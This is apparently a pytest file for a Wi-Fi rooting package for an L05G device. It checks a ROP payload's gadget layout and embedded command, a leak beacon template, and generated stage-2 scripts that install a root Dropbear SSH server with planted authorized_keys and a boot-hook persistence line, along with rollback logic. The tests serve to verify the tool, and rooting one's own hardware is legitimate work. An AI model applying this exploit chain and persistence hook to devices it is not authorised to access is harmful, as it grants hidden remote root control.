#!/usr/bin/env python3
"""Offline unit tests for the L05G Wi-Fi root package (unlock/wifi/).

Runs with pytest + stdlib ONLY (no speaker, no network, no pychromecast/aioquic/unicorn).
"""
import struct
import sys
from pathlib import Path

import pytest

PKG_DIR = Path(__file__).resolve().parents[1] / "wifi"  # package lives in unlock/wifi/
if str(PKG_DIR) not in sys.path:
    sys.path.insert(0, str(PKG_DIR))
if str(PKG_DIR / 'l05g_root_lib') not in sys.path:
    sys.path.insert(0, str(PKG_DIR / 'l05g_root_lib'))

import l05g_root as cli  # noqa: E402
import stage_gen  # noqa: E402
import runner  # noqa: E402
from build_leak_msg import build_beacon_template  # noqa: E402


def test_rop_payload_layout():
    eb = 0x10000000
    cmd = b"cd /data/chrome/tmp && echo ok"
    b = runner.build_rop_payload(eb, cmd)
    assert len(b) == 424
    assert struct.unpack_from('<I', b, 0x00)[0] == eb + runner.TRAMP_VPTR_OFF
    assert struct.unpack_from('<I', b, 0x08)[0] == eb + runner.G2_THUMB_OFF
    assert struct.unpack_from('<I', b, 0x0c)[0] == eb + runner.G_A_THUMB_OFF
    assert struct.unpack_from('<I', b, 0x34)[0] == eb + runner.POP_R1_THUMB_OFF
    assert struct.unpack_from('<I', b, 0x38)[0] == eb + runner.R_STR_OFF
    assert struct.unpack_from('<I', b, 0x3c)[0] == eb + runner.POPEN_THUMB_OFF
    assert struct.unpack_from('<I', b, 0x40)[0] == eb + runner.POP_R0_THUMB_OFF
    assert struct.unpack_from('<I', b, 0x44)[0] == 3600
    assert struct.unpack_from('<I', b, 0x48)[0] == eb + runner.SLEEP_THUMB_OFF
    assert b[0xa0:0xa0 + len(cmd)] == cmd
    assert b[0xa0 + len(cmd)] == 0
    with pytest.raises(AssertionError):
        runner.build_rop_payload(eb, b'x' * 300)


def test_template_fill_tokens():
    conn_hex = '0011223344556677'
    extra = runner.fill_payload_template(conn_hex)
    assert '@CONN_HEX@' not in extra and '@PX_HEX@' not in extra and '@UL_HEX@' not in extra
    assert conn_hex in extra
    for tok in ('@PX_OFFS@', '@UL_OFFS@'):
        assert tok not in extra


def test_beacon_template_dynamic():
    mhex, data_off, base_off, mlen = build_beacon_template('http://127.0.0.1:23456')
    m = bytes.fromhex(mhex)
    assert mlen == len(m)
    assert m[data_off:data_off + 120] == b'0' * 120
    assert m.find(b'/REP/') >= 0 and data_off == m.find(b'/REP/') + len('/REP/')
    assert base_off % 8 == 0


def test_start_ssh_script_key_only_and_gate():
    for port in (2222, 2299):
        s = stage_gen.start_ssh_script(port).decode('ascii')
        assert '-s' in s
        assert '-B' not in s and '-G' not in s
        assert 'unset ANDROID_PROPERTY_WORKSPACE' in s
        assert '/.ssh/authorized_keys' in s
        assert 'cp /data/ssh/authorized_keys /.ssh/authorized_keys' in s
        assert '/data/ssh/dropbear_ecdsa_host_key' in s
        assert ('-p %d' % port) in s


def test_stage_generation_tmp(tmp_path):
    (tmp_path / 'id_ecdsa.pub').write_text('ecdsa-sha2-nistp256 AAAATESTKEY unit-test\n')
    ts, meta, w_arg = stage_gen.make_stage(str(tmp_path), str(tmp_path / 'last_ts'), 2233, 'id_ecdsa.pub')
    s2 = (tmp_path / 'stage2.sh').read_bytes()
    start = (tmp_path / 'start_ssh.sh').read_bytes().decode('ascii')
    assert b'sshd_keys -t ecdsa -f' in s2 and b'-s 256' in s2
    assert b'/system.ro/etc/dhcpcd/adjust_resolv_conf_priority' in s2
    assert start == stage_gen.start_ssh_script(2233).decode('ascii')
    # Regression guard: Dropbear must never inherit /tmp/resolv.conf.lock flock fd from outer flock.
    assert len(start.splitlines()) == 10
    assert 'for _fd in 3 4 5 6 7 8 9;' in start and 'exec ${_fd}>&-' in start
    assert 'flock' not in s2.decode('ascii')  # stage2 must not nest a second flock on parent's lock
    w_arg_b64_head = stage_gen.base64.b64encode(s2)[:16] if hasattr(stage_gen, 'base64') else None
    assert w_arg.startswith(b'\n') and b'\nexit 0\n' in w_arg and b'\x00' not in w_arg
    assert b"echo 'IyEvYmluL3No" in w_arg
    # Syntax-check both generated scripts locally with /bin/sh -n (no execution, no network).
    import subprocess
    subprocess.run(['/bin/sh', '-n', str(tmp_path / 'start_ssh.sh')], check=True)
    subprocess.run(['/bin/sh', '-n', str(tmp_path / 'stage2.sh')], check=True)
    assert meta['ssh_port'] == 2233
    assert not (PKG_DIR / 'l05g_root_lib' / 'data' / 'adjust_resolv_conf_priority.orig').exists()
    assert not (PKG_DIR / 'l05g_root_lib' / 'data' / 'beacon_tmpl.json').exists()


def test_filter_hook_lines_preserves_other_changes():
    a = b'LD_LIBRARY_PATH=/lib\n'
    hook = b'sh /data/ssh/start_ssh.sh >> /data/ssh/dropbear.log 2>&1 &\n'
    b = b'echo other_admin_change\n'
    im = a + hook + b
    out = cli.filter_hook_lines(im)
    assert out == a + b
    assert out.endswith(b'\n')


def test_firmware_build_guard():
    rev, bver = cli.check_firmware_build({'cast_build_revision': '1.52.272222', 'build_version': '272222'}, False)
    assert rev == '1.52.272222' and bver == '272222'
    with pytest.raises(RuntimeError):
        cli.check_firmware_build({'cast_build_revision': '1.52.138277', 'build_version': '138277'}, False)
    with pytest.raises(RuntimeError):
        cli.check_firmware_build({}, False)
    rev, bver = cli.check_firmware_build({'cast_build_revision': '1.52.138277'}, True)
    assert rev == '1.52.138277'


def test_cli_help_and_dry_run_no_network(tmp_path, monkeypatch, capsys):
    def forbidden(*a, **k):
        raise AssertionError('Network/syscalls forbidden in --dry-run')

    monkeypatch.setattr(cli.socket, 'socket', forbidden)
    monkeypatch.setattr(cli.socket, 'create_connection', forbidden)
    monkeypatch.setattr(cli.urllib.request, 'urlopen', forbidden)
    monkeypatch.setattr(cli.subprocess, 'run', forbidden)
    monkeypatch.setattr(cli.subprocess, 'Popen', forbidden)

    assert cli.main(['--help']) == 0
    rc = cli.main(['root', '--target-ip', '192.0.2.55', '--state-dir', str(tmp_path / 'st'), '--dry-run'])
    assert rc == 0
    out = capsys.readouterr().out
    assert '"dry_run": true' in out and '192.0.2.55' in out

    rc2 = cli.main(['--rollback', '--target-ip', '192.0.2.55', '--dry-run'])
    assert rc2 == 0
    assert cli.main(['root', '--dry-run']) == 2


def test_cli_target_ip_required_and_defaults():
    p = cli.build_parser()
    args = p.parse_args(['root', '--target-ip', '192.0.2.99'])
    assert args.target_ip == '192.0.2.99'
    assert args.ssh_port == 2222
    assert args.attempts == 4
    assert args.quic_port == 0 and args.http_port == 0 and args.lab_port == 0
    # Default state dir must be outside the repository and user-home based
    assert cli.DEFAULT_STATE_DIR.startswith(str(Path.home()))
    assert str(PKG_DIR) not in cli.DEFAULT_STATE_DIR


def test_no_elf_or_xiaomi_files_in_package_tree():
    forbidden_names = {'adjust_resolv_conf_priority.orig', 'beacon_tmpl.json'}
    for p in PKG_DIR.rglob('*'):
        if not p.is_file():
            continue
        if '__pycache__' in p.parts:
            continue
        assert p.suffix not in ('.elf', '.o'), str(p)
        assert p.name not in forbidden_names, str(p)
        data = p.read_bytes()
        assert b'\x7fELF' not in data, 'ELF magic bytes found in %s' % str(p)


def test_rollback_script_pids_selection_fake_proc(tmp_path):
    """Fake /proc with NUL-separated cmdline: select ONLY sshd/dropbear with exact -p <port>."""
    import shutil
    import subprocess

    proot = tmp_path / 'proc'
    proot.mkdir()
    cases = {
        111: (b'/system/usr/bin/sshd\x00-R\x00-r\x00/key\x00-s\x00-p\x002222\x00-E\x00', True),   # listener
        112: (b'/system/usr/bin/sshd\x00-R\x00-r\x00/key\x00-s\x00-p\x002222\x00-E\x00', True),   # child session
        113: (b'sshd\x00-p2222\x00-s\x00', True),                                                  # -p2222 single-arg form
        114: (b'/bin/sh\x00-c\x00echo -p 2222 sshd\x00', False),                                  # shell mentioning string: must NOT match
        115: (b'/system/usr/bin/sshd\x00-s\x00-p\x002220\x00', False),                             # different port prefix 2220: must NOT match
        116: (b'/system/usr/bin/sshd\x00-s\x00-p\x0022220\x00', False),                            # port 22220 prefix-trap: must NOT match
        117: (b'/usr/bin/python3\x00server.py\x00-p\x002222\x00', False),                         # non-sshd argv0: must NOT match
    }
    for pid, (cmdline, _want) in cases.items():
        d = proot / str(pid)
        d.mkdir()
        (d / 'cmdline').write_bytes(cmdline)
        comm_name = b'sshd\n' if b'sshd' in cmdline.split(b'\x00')[0] else b'sh\n'
        (d / 'comm').write_bytes(comm_name)

    shell_lines = cli.build_sshd_port_pids_shell(2222, proc_root=str(proot), out_var='PIDS')
    script = '\n'.join(shell_lines) + '\necho "FOUND:${PIDS}"\n'
    sh_variants = []
    busybox = shutil.which('busybox')
    if busybox:
        sh_variants.append([busybox, 'ash', '-c', script])
    sh_variants.append(['/bin/sh', '-c', script])
    for sh_cmd in sh_variants:
        r = subprocess.run(sh_cmd, capture_output=True, text=True, timeout=15)
        assert r.returncode == 0, r.stderr
        line = [l for l in r.stdout.splitlines() if l.startswith('FOUND:')][0]
        found = sorted(int(x) for x in line[len('FOUND:'):].split())
        expected = sorted(pid for pid, (_c, want) in cases.items() if want)
        assert found == expected, (sh_cmd[:2], found, expected, r.stderr)


def test_rollback_final_script_order_and_single_ssh_session(tmp_path, monkeypatch):
    """Rollback must remove files and kill sshd in ONE final ssh_run, never after deleting keys in an earlier call."""
    pub = 'ecdsa-sha2-nistp256 AAAAC3NzaC1lZDI1NTE5AAAAITestOnlyNotARealKey unit@test'
    script = cli.build_rollback_final_script(2222, pub_key_line=pub)
    assert 'rm -rf /data/ssh' in script
    assert 'DSSH_GONE' in script and 'RB_PREPARED' in script
    assert 'kill -9 "$n"' in script
    # Kills MUST be the final action after cleanup and sync, never before rm -rf /data/ssh.
    assert script.index('rm -rf /data/ssh') < script.index('RB_PREPARED') < script.index('kill -9 "$n"')
    assert '/.ssh/authorized_keys' in script
    import subprocess
    subprocess.run(['/bin/sh', '-n'], input=script.encode('ascii'), check=True)
    busybox = __import__('shutil').which('busybox')
    if busybox:
        subprocess.run([busybox, 'ash', '-n', '-s'], input=script.encode('ascii'), check=True)

    # Mock SSH: simulate stateful authorized_keys removal after cleanup. Assert only ONE call touches rm/kill.
    calls = []
    state = {'im': b'line1\nsh /data/ssh/start_ssh.sh >> /data/ssh/dropbear.log 2>&1 &\nline3\n', 'keys_present': True}

    def fake_ssh(target, port, key, cmd, timeout=20, input_bytes=None):
        calls.append((cmd, input_bytes))
        if cmd.startswith('cat /system/usr/bin/insert_modules.sh'):
            return __import__('subprocess').CompletedProcess(cmd, 0, state['im'], b'')
        if cmd.startswith('cat > /system/usr/bin/insert_modules.sh'):
            state['im'] = input_bytes
            return __import__('subprocess').CompletedProcess(cmd, 0, b'', b'')
        if '/bin/base64 -d > ' in cmd and 'l05g_rb_' in cmd:
            # Decode and verify embedded script does BOTH rm and kill (single session).
            b64 = cmd.split('echo ', 1)[1].split(' | ', 1)[0]
            decoded = cli.base64.b64decode(b64).decode('ascii')
            assert 'rm -rf /data/ssh' in decoded and 'kill -9 "$n"' in decoded
            state['keys_present'] = False
            # Simulate connection dropped by killing sshd (rc=255 or success with output)
            return __import__('subprocess').CompletedProcess(cmd, 0, b'DSSH_GONE\nRB_PREPARED\n', b'')
        raise AssertionError('Unexpected SSH command in rollback: %s' % cmd[:120])

    monkeypatch.setattr(cli, 'root_ssh_ok', lambda *a, **k: True)
    monkeypatch.setattr(cli, 'ssh_run', fake_ssh)
    tcp_checks = {'n': 0}

    def fake_tcp(*a, **k):
        tcp_checks['n'] += 1
        return False  # port closed

    monkeypatch.setattr(cli, 'tcp_open', fake_tcp)
    import types
    key_file = tmp_path / 'id_ecdsa'
    key_file.write_text('dummy')
    (tmp_path / 'id_ecdsa.pub').write_text(pub + '\n')
    args = types.SimpleNamespace(target_ip='192.0.2.10', ssh_port=2222, key=str(key_file), state_dir=str(tmp_path))
    monkeypatch.setattr(cli.time, 'sleep', lambda *a, **k: None)
    rc = cli.rollback_install(args)
    assert rc == 0
    # Exactly 4 SSH calls: read IM, write IM, verify IM, final combined cleanup+kill.
    assert len(calls) == 4, calls
    assert state['im'] == b'line1\nline3\n'
    # Re-run when hook already absent -> read IM + final cleanup+kill (no IM write/verify calls).
    calls.clear()
    rc2 = cli.rollback_install(args)
    assert rc2 == 0
    assert len(calls) == 2, calls
    assert calls[0][0] == 'cat /system/usr/bin/insert_modules.sh'
    assert '/bin/base64 -d > ' in calls[1][0]


def test_stage2_stale_sshd_kill_uses_builtins_not_tr(tmp_path):
    (tmp_path / 'id_ecdsa.pub').write_text('ecdsa-sha2-nistp256 AAAATESTKEY unit-test\n')
    ts, meta, w_arg = stage_gen.make_stage(str(tmp_path), str(tmp_path / 'last_ts'), 2222, 'id_ecdsa.pub')
    s2 = (tmp_path / 'stage2.sh').read_text()
    assert 'IFS= read -r cm' in s2
    assert 'kill -9 "$n"' in s2
    # No external tr-based cmdline parsing in stage2 or rollback scripts
    assert 'tr ' not in s2 and "tr '" not in s2
    rb = cli.build_rollback_final_script(2222, 'ecdsa-sha2-nistp256 AAAA test')
    assert 'tr ' not in rb
